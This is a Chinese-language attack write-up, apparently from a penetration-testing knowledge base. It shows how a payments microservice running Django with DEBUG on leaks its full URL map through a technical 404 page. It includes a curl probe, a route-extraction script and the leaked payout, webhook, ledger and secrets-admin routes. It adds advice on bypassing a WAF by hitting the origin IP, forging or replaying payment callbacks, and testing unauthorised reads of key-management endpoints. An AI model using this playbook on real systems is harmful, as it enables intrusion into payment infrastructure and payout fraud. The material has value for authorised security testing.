# 支付微服务 dev 实例 Django DEBUG=True → 技术 404 泄露完整 URLconf（220 条）

## 一句话
匿名 GET `<PAYMENTS_DEV_HOST>/api/v1/webhooks/<随机>/` 返回 404，但 body 是 ~65KB 的 Django technical 404 页，逐条列出 root URLconf 全部 220 条路由：支付通道 webhook、出款发起、内部转账/账本交接、限额/风控、密钥与 API key 管理端点全图。

与 kb id=968 的关系：968 是通用技术条目（DEBUG 404 拿 URLconf + `/__error__/` 打 technical 500 拿完整 settings）；本条是支付微服务实例上的具体路由清单，用于出款链路还原与回调伪造点定位。

## 前置条件
- 目标 Django 以 `DEBUG = True` 运行（本例为 dev 环境实例，`config.urls`）
- 无需认证、无需 Cookie、无需任何头
- 本机有系统代理时用 `--noproxy '*'` 直连，否则代理错误页会污染判定
- 入口可能只反代了某个前缀（本例仅 `/api/v1/webhooks/*`），见文末"边界"

## 复现步骤

### 1) 探针
```bash
curl -sS --noproxy '*' -o page404.html \
  -w "%{http_code} %{size_download}\n" \
  "https://<PAYMENTS_DEV_HOST>/api/v1/webhooks/__nonexo_16131__/"
# 实测：404 65564（body: <title>Page not found at /api/v1/webhooks/__nonexo_16131__/</title>）
# 另一次（finding 435）打 include 根 /api/v1/webhooks/：404 65513
```
判据：
- 命中：body 含 `Using the URLconf defined in config.urls` 与 `Django tried these URL patterns, in this order:`
- 未命中：几 KB 自定义 404 页（DEBUG 关）；~146B 的 nginx 默认 404（前置层拦截，非 Django 形态）

### 2) 提取路由
```bash
python3 - <<'PY'
import re,html
s=open('page404.html',encoding='utf-8',errors='replace').read()
b=re.search(r'Using the URLconf defined in(.*?)(?:The current path|You.re seeing this error)',s,re.S).group(1)
for c in re.findall(r'<code>(.*?)</code>',b,re.S):
    c=html.unescape(re.sub('<[^>]+>','',c)).strip()
    if c: print(c)
PY
```

## 泄露的路由（分类摘录，均为 404 页原文，`[name=...]` 为 Django 路由名）

### 公开 API：出款发起与支付通道
```
api/v1/withdraw/kyc/                          [withdraw-kyc]
api/v1/withdraw/methods/                      [withdraw-methods]
api/v1/withdraw/quote/                        [withdraw-quote]
api/v1/withdraw/add-method/                   [withdraw-add-method]
api/v1/withdraw/payout/                       [withdraw-payout]
api/v1/withdraw/gateway/payout/               [withdraw-gateway-payout]
api/v1/withdraw/stripe/payout/                [withdraw-stripe-payout]
api/v1/withdraw/bank-auth-session/            [withdraw-bank-auth-session]
api/v1/payments/stripe/onboarding/            [stripe-onboarding]
api/v1/payments/gateway/card/                 [gateway-card-payment]
api/v1/payments/gateway/card/public-key/      [gateway-card-public-key]
api/v1/payments/coinflow/direct/              [coinflow-direct-checkout]
api/v1/payments/coinflow/direct/<uuid:session_id>/status/
api/v1/payments/coinflow/direct/bank-accounts/
api/v1/payments/coinflow/direct/interac-contacts/
api/v1/payments/coinflow/direct/paypal-accounts/
api/v1/payments/coinflow/deposit-limits/      [coinflow-deposit-limits]
api/v1/payments/coinflow/paypal/config/       [coinflow-paypal-config]
api/v1/payments/coinflow/apple-pay/           [coinflow-apple-pay-checkout]
api/v1/payments/coinflow/apple-pay/merchant-session/
api/v1/payments/coinflow/google-pay/          [coinflow-google-pay-checkout]
api/v1/payments/coinflow/totals/              [coinflow-deposit-totals]
api/v1/onramper/session/
api/v1/providers/                             [provider-list]
api/v1/providers/<str:provider>/methods/      [provider-methods]
api/v1/launch/                                [unified-launch]
api/v1/launch/available/                      [available-providers]
```

### 回调入口（伪造/重放的目标）
```
api/v1/webhooks/coinflow/          [webhook-coinflow]
api/v1/webhooks/gateway-io/        [webhook-gateway-io]
api/v1/webhooks/fireblocks/        [webhook-fireblocks]
api/v1/webhooks/stripe/            [webhook-stripe]
api/v1/webhooks/stripe-payouts/    [webhook-stripe-payouts]
api/v1/webhooks/integration/       [webhook-integration]
# 后台侧重放/调试：
transactions/<uuid:txn_id>/replay-webhook/<uuid:event_id>/
outbound-webhooks/subscriptions/<uuid:sub_id>/rotate-secret/
outbound-webhooks/subscriptions/<uuid:sub_id>/test-event/
outbound-webhooks/deliveries/<uuid:delivery_id>/replay/
```

### 交易 / 内部转账 / 账务
```
api/v1/transactions/                              [transaction-list]
api/v1/transactions/<uuid:transaction_id>/         [transaction-detail]
api/v1/transactions/<uuid:transaction_id>/refund/  [transaction-refund]
api/v1/transactions/lookup/
api/v1/internal-transfers/                         [internal-transfer-create]
api/v1/internal-transfers/report/
api/v1/internal-transfers/lookup/
api/v1/internal-transfers/<uuid:transfer_id>/confirm/
api/v1/internal-transfers/<uuid:transfer_id>/void/
api/v1/ledger-handoff/
api/v1/owners/
api/v1/deposit-limits/
api/v1/crypto/
```

### 风控 / 限额
```
api/v1/risk-insights/player-profile/
api/v1/risk/duplicates/ 、risk/duplicates/<uuid:owner_id>/
api/v1/risk/funding/<uuid:owner_id>/latest/
api/v1/support/duplicates/<uuid:owner_id>/
admin-panel/method-limits/ 、method-limits/<uuid:limit_id>/update/
admin-panel/instant-cap/ 、instant-cap/set/
admin-panel/withdrawals/risk/ 、withdrawals/risk/authorize/
admin-panel/withdrawals/risk/<uuid:txn_id>/decide/
admin-panel/risk-whitelist/ 、risk-whitelist/add/
admin-panel/withdrawal-whitelist/ 、withdrawal-whitelist/<uuid:entry_pk>/cap/
```

### 后台管理面（密钥与出款审批）
```
admin-panel/config/secrets/                        [secrets-view]
admin-panel/api-keys/                              [api-key-list]
admin-panel/api-keys/new/                          [api-key-create]
admin-panel/api-keys/<uuid:key_pk>/revoke/         [api-key-revoke]
admin-panel/login/                                 [login]
admin-panel/logout/
admin-panel/withdrawals/queue/                     [withdrawal-queue]
admin-panel/withdrawals/queue/bulk-approve/
admin-panel/withdrawals/queue/bulk-escalate/
admin-panel/withdrawals/queue/bulk-request-kyc/
admin-panel/withdrawals/auto/                      [auto-withdraw]
admin-panel/withdrawals/auto/export.csv
admin-panel/withdrawals/queue/player/<uuid:owner_id>/panel/ 、.../lookup/
admin-panel/transactions/<uuid:txn_id>/{retry-authorize,retry-capture,manual-capture,
    force-reverse-withdrawal,refund,elantil-rollback,gateway-approve,gateway-reject}/
admin-panel/adjustments/player/<uuid:player_id>/{create,add-wallet,wipe}/
admin-panel/adjustments/approvals/<uuid:request_id>/{approve,cancel,send}/
admin-panel/customers/lookup/ 、customers/<uuid:player_id>/pin/
admin-panel/users/ 、users/save/
admin-panel/dlq/failed-task/<uuid:task_id>/{replay,resolve}/
admin-panel/reports/run-reconciler/
admin-panel/crypto/config/ 、crypto/config/<uuid:asset_id>/{toggle,policy}/
admin-panel/providers/<uuid:provider_pk>/edit/
```

### 文档 / 自身接口
```
api/v1/docs/                    [api-docs-root]
api/v1/docs/transactions/
api/v1/docs/openapi.yaml        [api-docs-openapi-spec]   ← 注意：本入口不可直读，见下节
metrics                         [prometheus-django-metrics]
health/ 、health/ready/ 、healthz/
```

注意：后台路由在 404 页中是 include 展开的，前缀按 `admin-panel/` 拼；页面同时存在 `admin-panel/<path:rest>` 兜底。实际访问前先用 `/admin-panel/login/` 或 `/login/` 对照，确认前缀与是否套了统一鉴权。

## 边界：外层 nginx 只反代 `/api/v1/webhooks/*`（finding 483 实测）

这是本实例最容易被浪费时间的点——URLconf 里有 220 条，但公网从这个入口只进去一小节：

```
GET /api/v1/webhooks/__nonexo_16131__/   → 404, 65564B, text/html, Django 技术页（命中）
GET /api/v1/docs/openapi.yaml            → 404,   146B, nginx 默认页（非 Django）
```

结论：
- 该域名对外只把 `/api/v1/webhooks/*` 反代到 Django 应用；其余 `/api/v1/*`、`/admin-panel/*` 由外层 nginx 直接 404。
- 所以 `withdraw/payout/`、`internal-transfers/`、`ledger-handoff/`、`admin-panel/config/secrets/` 等虽然出现在 URLconf 里，**从公网这一入口不可直接读取/调用**。
- 用途变化：URLconf 全图在这里的价值是"接口目录 + 参数/命名线索"，用于还原出款链路契约；要验证可达性必须另找暴露面（同 dev 环境的其它 ingress、未过 nginx 的源站端口、内网/后台入口）。
- 判据非常简单：看响应体大小与是否含 `Using the URLconf defined in`。数十 KB HTML = Django 技术页；~146B = nginx 默认 404。

## 判据汇总
- 命中：404 + 技术页关键词 + 数百条 `<code>` 路由
- 不命中：自定义小 404、~146B nginx 404、CDN HTML 首页

## 常见失败原因
1. DEBUG 已关闭（生产实例常见）→ 自定义 404，无路由
2. 前置 WAF/CDN 改写 404 或按路径拦截 → `--resolve <host>:443:<源 IP>` 直连，浏览器 UA
3. 响应 gzip 截断 → `--compressed`，落盘后解析而不是看终端
4. 把"路由出现在 URLconf"当作"可匿名访问" → 每条都要实测 401/403/200；本例更极端：大部分路由连反代都没进
5. `/api/v1/webhooks/` 命中 404 是正常的：它是 include 根，没有子路由匹配；换成任意随机 path 也可触发
6. 只反代了 webhooks 前缀的实例 → 别在 `/api/v1/withdraw/*` 上反复试探，先确认边界

## 影响与后续
- 直接给出 6 个支付通道回调入口 → 回调签名校验/重放测试的精确目标（且这些是本例唯一公网可达的 Django 路径）
- `/config/secrets/`、`/api-keys/` 给出密钥管理端点 → 后续找其它暴露面时优先测未授权读取
- 出款链路契约：`withdraw/quote/` → `withdraw/payout/`（或 gateway/stripe 分支）→ `withdrawals/queue/` 人工审批 → `withdrawals/auto/` 自动出款；限额在 `method-limits/`、`instant-cap/`、`deposit-limits/`；内部走账 `internal-transfers/` + `ledger-handoff/`；对账 `reports/run-reconciler/`、`transactions/replay-webhook/`
- 回调伪造验证点：`replay-webhook` 与 `outbound-webhooks/*/rotate-secret`
- 拿到路由名后建议与同环境另一套 dev 实例（如注入了同一 URLconf 的前端服务、或 `__error__` 泄露的 settings）交叉比对，补全 prefix 与鉴权方式
